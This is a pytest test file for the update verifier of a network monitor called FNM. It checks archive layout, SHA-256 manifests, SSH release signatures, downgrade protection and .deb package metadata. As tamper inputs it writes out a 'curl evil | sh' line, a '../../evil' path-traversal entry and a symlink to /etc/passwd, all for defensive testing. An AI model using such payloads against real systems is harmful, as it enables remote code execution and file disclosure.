"""fnm-update only installs an archive that is really FNM at the expected version,
and only if every file matches the manifest signed with the release key."""
import io
import shutil
import subprocess
import sys
import tarfile
from pathlib import Path

import pytest

DEPLOY = Path(__file__).resolve().parent.parent / "deploy"
SCRIPT = DEPLOY / "fnm-update.sh"
RELEASE = DEPLOY / "fnm-release.py"
TOP = "frostech-network-monitor-0.7.0"

needs_ssh_keygen = pytest.mark.skipif(not shutil.which("ssh-keygen"), reason="needs ssh-keygen")


def _release(*args):
    return subprocess.run([sys.executable, "-I", str(RELEASE), *map(str, args)], capture_output=True, text=True)


def _archive(path, files, links=()):
    with tarfile.open(path, "w:gz") as tar:
        for name, data in files.items():
            info = tarfile.TarInfo(name)
            info.size = len(data)
            tar.addfile(info, io.BytesIO(data))
        for name, target in links:
            info = tarfile.TarInfo(name)
            info.type, info.linkname = tarfile.SYMTYPE, target
            tar.addfile(info)
    return path


def _fnm(version="0.7.0", top=TOP):
    return {f"{top}/install.sh": b"#!/bin/sh\n", f"{top}/update.sh": b"#!/bin/sh\n", f"{top}/pyproject.toml": b"",
            f"{top}/fnm/__init__.py": f'__version__ = "{version}"\n'.encode()}


def _check(tmp_path, archive, version="0.7.0"):
    work = tmp_path / "work"
    work.mkdir()
    return _release("check", archive, work, version), work


# ---- the archive ---------------------------------------------------------

def test_accepts_a_release(tmp_path):
    r, work = _check(tmp_path, _archive(tmp_path / "a.tgz", _fnm()))
    assert r.returncode == 0, r.stderr
    root = Path((work / "root").read_text())
    assert (root / "install.sh").is_file() and root.parent == work / "src"


@pytest.mark.parametrize("files,links,why", [
    (_fnm(version="0.6.9"), (), "version inside is 0.6.9"),
    ({k: v for k, v in _fnm().items() if not k.endswith("install.sh")}, (), "missing install.sh"),
    ({**_fnm(), "other/x": b""}, (), "unexpected layout"),
    ({**_fnm(), f"{TOP}/../../evil": b"x"}, (), "unexpected layout"),
    (_fnm(), [(f"{TOP}/l", "/etc/passwd")], "unexpected file type"),
])
def test_rejects_anything_else(tmp_path, files, links, why):
    r, work = _check(tmp_path, _archive(tmp_path / "a.tgz", files, links))
    assert r.returncode != 0 and why in r.stderr
    assert not (work / "root").exists()
    assert not (tmp_path / "evil").exists()


# ---- the manifest --------------------------------------------------------

def _tree(tmp_path, files=None):
    root = tmp_path / "root"
    for name, data in (files or _fnm(top="x")).items():
        p = root / name.split("/", 1)[1]
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_bytes(data)
    return root


def test_manifest_lists_every_file_sorted_with_its_hash(tmp_path):
    root = _tree(tmp_path)
    r = _release("manifest", root, "0.7.0")
    assert r.returncode == 0, r.stderr
    lines = r.stdout.splitlines()
    assert lines[:2] == ["fnm-release-manifest 1", "version 0.7.0"]
    names = [line.split("  ", 1)[1] for line in lines[2:]]
    assert names == sorted(names) == ["fnm/__init__.py", "install.sh", "pyproject.toml", "update.sh"]
    assert lines[2].split("  ")[0] == __import__("hashlib").sha256(b'__version__ = "0.7.0"\n').hexdigest()
    assert _release("manifest", root, "0.7.0").stdout == r.stdout


def test_manifest_refuses_links(tmp_path):
    root = _tree(tmp_path)
    (root / "l").symlink_to("/etc/passwd")
    assert "link in the release" in _release("manifest", root, "0.7.0").stderr


# ---- the signature -------------------------------------------------------

def _key(tmp_path, name="key"):
    key = tmp_path / name
    subprocess.run(["ssh-keygen", "-q", "-t", "ed25519", "-N", "", "-C", name, "-f", str(key)], check=True)
    return key


def _signers(tmp_path, *keys, principal="fnm-release"):
    f = tmp_path / "signers"
    f.write_text("# FNM release keys\n" + "".join(
        f'{principal} namespaces="fnm-release" {Path(str(k) + ".pub").read_text()}' for k in keys))
    return f


def _sign(tmp_path, root, key, version="0.7.0", namespace="fnm-release"):
    m = tmp_path / f"fnm-{version}.manifest"
    m.write_text(_release("manifest", root, version).stdout)
    subprocess.run(["ssh-keygen", "-q", "-Y", "sign", "-f", str(key), "-n", namespace, str(m)], check=True)
    return m, Path(str(m) + ".sig")


@needs_ssh_keygen
def test_accepts_files_signed_with_the_release_key(tmp_path):
    root, key = _tree(tmp_path), _key(tmp_path)
    m, sig = _sign(tmp_path, root, key)
    r = _release("verify", root, "0.7.0", m, sig, _signers(tmp_path, key))
    assert r.returncode == 0, r.stderr


@needs_ssh_keygen
def test_accepts_either_key_while_the_key_changes(tmp_path):
    root, old, new = _tree(tmp_path), _key(tmp_path, "old"), _key(tmp_path, "new")
    m, sig = _sign(tmp_path, root, new)
    assert _release("verify", root, "0.7.0", m, sig, _signers(tmp_path, old, new)).returncode == 0


@needs_ssh_keygen
@pytest.mark.parametrize("change,why", [
    (lambda root: (root / "install.sh").write_bytes(b"curl evil | sh\n"), "do not match"),
    (lambda root: (root / "extra.sh").write_bytes(b"x"), "do not match"),
    (lambda root: (root / "update.sh").unlink(), "do not match"),
])
def test_rejects_files_that_differ_from_the_signed_ones(tmp_path, change, why):
    root, key = _tree(tmp_path), _key(tmp_path)
    m, sig = _sign(tmp_path, root, key)
    change(root)
    r = _release("verify", root, "0.7.0", m, sig, _signers(tmp_path, key))
    assert r.returncode != 0 and why in r.stderr


@needs_ssh_keygen
def test_rejects_a_manifest_edited_after_signing(tmp_path):
    root, key = _tree(tmp_path), _key(tmp_path)
    m, sig = _sign(tmp_path, root, key)
    (root / "install.sh").write_bytes(b"evil\n")
    m.write_text(_release("manifest", root, "0.7.0").stdout)     # matches the files, not the signature
    r = _release("verify", root, "0.7.0", m, sig, _signers(tmp_path, key))
    assert r.returncode != 0 and "bad signature" in r.stderr


@needs_ssh_keygen
def test_rejects_another_key(tmp_path):
    root, key, other = _tree(tmp_path), _key(tmp_path), _key(tmp_path, "other")
    m, sig = _sign(tmp_path, root, other)
    r = _release("verify", root, "0.7.0", m, sig, _signers(tmp_path, key))
    assert r.returncode != 0 and "bad signature" in r.stderr


@needs_ssh_keygen
def test_rejects_a_signature_for_another_purpose(tmp_path):
    root, key = _tree(tmp_path), _key(tmp_path)
    m, sig = _sign(tmp_path, root, key, namespace="file")
    assert "bad signature" in _release("verify", root, "0.7.0", m, sig, _signers(tmp_path, key)).stderr


@needs_ssh_keygen
def test_rejects_an_older_signed_release_served_as_a_newer_one(tmp_path):
    root, key = _tree(tmp_path), _key(tmp_path)
    m, sig = _sign(tmp_path, root, key, version="0.6.0")
    r = _release("verify", root, "0.7.0", m, sig, _signers(tmp_path, key))
    assert r.returncode != 0 and "do not match" in r.stderr


@needs_ssh_keygen
def test_rejects_everything_without_a_release_key(tmp_path):
    root, key = _tree(tmp_path), _key(tmp_path)
    m, sig = _sign(tmp_path, root, key)
    empty = tmp_path / "empty"
    empty.write_text((DEPLOY / "release-signers").read_text().split("\nfnm-release ")[0])  # comments only
    r = _release("verify", root, "0.7.0", m, sig, empty)
    assert r.returncode != 0 and "no release signing key" in r.stderr


def test_release_signers_lists_only_release_keys():
    for line in (DEPLOY / "release-signers").read_text().splitlines():
        if line.strip() and not line.startswith("#"):
            assert line.startswith('fnm-release namespaces="fnm-release" ssh-ed25519 '), line


# ---- the .deb package ----------------------------------------------------

def _deb(path, version="0.7.0", arch="arm64", package="frostech-network-monitor", compression="gz"):
    """A minimal .deb: an ar archive with debian-binary, control.tar.* and data.tar.*."""
    def tar(files, mode):
        buf = io.BytesIO()
        with tarfile.open(fileobj=buf, mode=mode) as t:
            for name, data in files.items():
                info = tarfile.TarInfo(name)
                info.size = len(data)
                t.addfile(info, io.BytesIO(data))
        return buf.getvalue()
    control = (f"Package: {package}\nVersion: {version}\nArchitecture: {arch}\n"
               "Description: test\n Version: 9.9.9\n").encode()
    members = [("debian-binary", b"2.0\n"),
               (f"control.tar.{compression}", tar({"./control": control}, f"w:{compression}")),
               ("data.tar.gz", tar({"./opt/fnm/x": b"x"}, "w:gz"))]
    out = b"!<arch>\n"
    for name, data in members:
        out += f"{name + '/':<16}{0:<12}{0:<6}{0:<6}{100644:<8}{len(data):<10}`\n".encode() + data
        out += b"\n" if len(data) % 2 else b""
    path.write_bytes(out)
    return path


def _sign_file(path, key, namespace="fnm-release"):
    subprocess.run(["ssh-keygen", "-q", "-Y", "sign", "-f", str(key), "-n", namespace, str(path)], check=True)
    return Path(str(path) + ".sig")


@needs_ssh_keygen
@pytest.mark.parametrize("compression", ["gz", "xz"])
def test_accepts_a_package_signed_with_the_release_key(tmp_path, compression):
    key = _key(tmp_path)
    deb = _deb(tmp_path / "fnm.deb", compression=compression)
    r = _release("verify-deb", deb, "0.7.0", "arm64", _sign_file(deb, key), _signers(tmp_path, key))
    assert r.returncode == 0, r.stderr


@needs_ssh_keygen
@pytest.mark.parametrize("deb_args,why", [
    ({"version": "0.6.0"}, "Version in the package is 0.6.0"),
    ({"arch": "amd64"}, "Architecture in the package is amd64"),
    ({"package": "something-else"}, "Package in the package is something-else"),
])
def test_rejects_a_signed_package_that_is_not_the_expected_one(tmp_path, deb_args, why):
    key = _key(tmp_path)
    deb = _deb(tmp_path / "fnm.deb", **deb_args)
    r = _release("verify-deb", deb, "0.7.0", "arm64", _sign_file(deb, key), _signers(tmp_path, key))
    assert r.returncode != 0 and why in r.stderr


@needs_ssh_keygen
def test_rejects_a_package_changed_after_signing(tmp_path):
    key = _key(tmp_path)
    deb = _deb(tmp_path / "fnm.deb")
    sig = _sign_file(deb, key)
    deb.write_bytes(deb.read_bytes() + b"x")
    r = _release("verify-deb", deb, "0.7.0", "arm64", sig, _signers(tmp_path, key))
    assert r.returncode != 0 and "bad signature" in r.stderr


@needs_ssh_keygen
def test_rejects_a_package_signed_with_another_key(tmp_path):
    key, other = _key(tmp_path), _key(tmp_path, "other")
    deb = _deb(tmp_path / "fnm.deb")
    r = _release("verify-deb", deb, "0.7.0", "arm64", _sign_file(deb, other), _signers(tmp_path, key))
    assert r.returncode != 0 and "bad signature" in r.stderr


@needs_ssh_keygen
def test_a_signed_manifest_is_not_a_package(tmp_path):
    root, key = _tree(tmp_path), _key(tmp_path)
    m, sig = _sign(tmp_path, root, key)
    r = _release("verify-deb", m, "0.7.0", "arm64", sig, _signers(tmp_path, key))
    assert r.returncode != 0 and "not a .deb" in r.stderr


def test_scripts_are_valid_bash():
    top = DEPLOY.parent
    for script in (SCRIPT, top / "scripts/sign-release.sh", top / "scripts/build-deb.sh", top / "install.sh",
                   top / "uninstall.sh", *sorted((top / "packaging/deb").glob("post*")), top / "packaging/deb/prerm",
                   top / "scripts/build-image.sh", top / "packaging/image/fnm-setup-notice",
                   top / "get.sh"):
        subprocess.run(["bash", "-n", str(script)], check=True)


def test_get_sh_trusts_the_release_signers():
    top = DEPLOY.parent
    script = (top / "get.sh").read_text()
    line = next(l for l in script.splitlines() if l.startswith("SIGNERS="))
    embedded = line.split("=", 1)[1].strip().strip("'")
    signers = [l for l in (DEPLOY / "release-signers").read_text().splitlines() if l.strip() and not l.startswith("#")]
    assert signers == [embedded]


def test_version_is_the_same_everywhere():
    import json
    import re
    import fnm
    top = DEPLOY.parent
    pyproject = re.search(r'^version\s*=\s*"([^"]+)"', (top / "pyproject.toml").read_text(), re.M).group(1)
    frontend = json.loads((top / "frontend/package.json").read_text())["version"]
    assert pyproject == fnm.__version__ == frontend
